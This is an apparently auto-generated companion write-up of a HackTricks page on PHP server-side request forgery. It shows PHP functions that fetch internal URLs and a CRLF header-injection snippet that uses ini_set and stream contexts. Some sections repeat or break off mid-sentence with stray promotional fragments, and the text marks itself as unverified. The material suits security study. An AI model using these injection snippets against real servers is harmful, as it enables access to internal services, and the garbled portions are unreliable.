# PHP SSRF

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-89AA6CE31B2EE8DC`
> Repository: shishirsub10/hacktricks
> Original path: network-services-pentesting/pentesting-web/php-tricks-esp/php-ssrf.md
> Source: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/network-services-pentesting/pentesting-web/php-tricks-esp/php-ssrf.md
> License: custom/see LICENSE
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `ssrf`
**Platform:** Unknown
**Difficulty:** 

## Description

Some function such as file\_get\_contents(), fopen(), file(), md5\_file() accept URLs as input that they will follow making possible SSRF vulnerabilities if the use can control the data:

## Concept

Some function such as file\_get\_contents(), fopen(), file(), md5\_file() accept URLs as input that they will follow making possible SSRF vulnerabilities if the use can control the data:

## Objective

Reproduce the documented solution for PHP SSRF and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- SSRF PHP functions
- CRLF
- CRLF (command 2)

## Tools

file

## Phases

### analysis: SSRF PHP functions

Some function such as file\_get\_contents(), fopen(), file(), md5\_file() accept URLs as input that they will follow making possible SSRF vulnerabilities if the use can control the data:

```php
file_get_contents("http://127.0.0.1:8081");
fopen("http://127.0.0.1:8081", "r");
file("http://127.0.0.1:8081");
md5_file("http://127.0.0.1:8081");
```

### analysis: CRLF

Moreover, in some cases it might be even possible to send arbitrary headers via CRLF "vulnerabilities" in the previous functions: {% hint style="warning" %} For more info about that CRLF vuln, check this bug https://bugs.php.net/bug.php?id=81680\&edit=1 {% endhint %} Note that these function might have other methods to set arbitrary headers in requests, like: Try Hard Security Group {% embed url="https://discord.gg/tryhardsecurity" %} Learn AWS hacking from zero to hero with htARTE (HackTricks A

```php
# The following will create a header called from with value Hi and 
# an extra header "Injected: I HAVE IT"
ini_set("from", "Hi\r\nInjected: I HAVE IT");
file_get_contents("http://127.0.0.1:8081");

GET / HTTP/1.1
From: Hi
Injected: I HAVE IT
Host: 127.0.0.1:8081
Connection: close

# Any of the previously mentioned functions will send those headers
```

### analysis: CRLF (command 2)

Moreover, in some cases it might be even possible to send arbitrary headers via CRLF "vulnerabilities" in the previous functions: {% hint style="warning" %} For more info about that CRLF vuln, check this bug https://bugs.php.net/bug.php?id=81680\&edit=1 {% endhint %} Note that these function might have other methods to set arbitrary headers in requests, like: Try Hard Security Group {% embed url="https://discord.gg/tryhardsecurity" %} Learn AWS hacking from zero to hero with htARTE (HackTricks A

```php
$url = "";

$options = array(
  'http'=>array(
    'method'=>"GET",
    'header'=>"Accept-language: en\r\n" .
              "Cookie: foo=bar\r\n" .  // check function.stream-context-create on php.net
              "User-Agent: Mozilla/5.0 (iPad; U; CPU OS 3_2 like Mac OS X; en-us) AppleWebKit/531.21.10 (KHTML, like Gecko) Version/4.0.4 Mobile/7B334b Safari/531.21.102011-10-16 20:23:10\r\n" // i.e. An iPad 
  )
);

$context = stream_context_create($options);
$file = file_get_contents($url, false, $context);
```

## Source

- Repository: `shishirsub10/hacktricks`
- Path: `network-services-pentesting/pentesting-web/php-tricks-esp/php-ssrf.md`
- Commit: `fcad8c5032a6cd8acbc7efe7ec98c91c36953915`
- URL: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/network-services-pentesting/pentesting-web/php-tricks-esp/php-ssrf.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
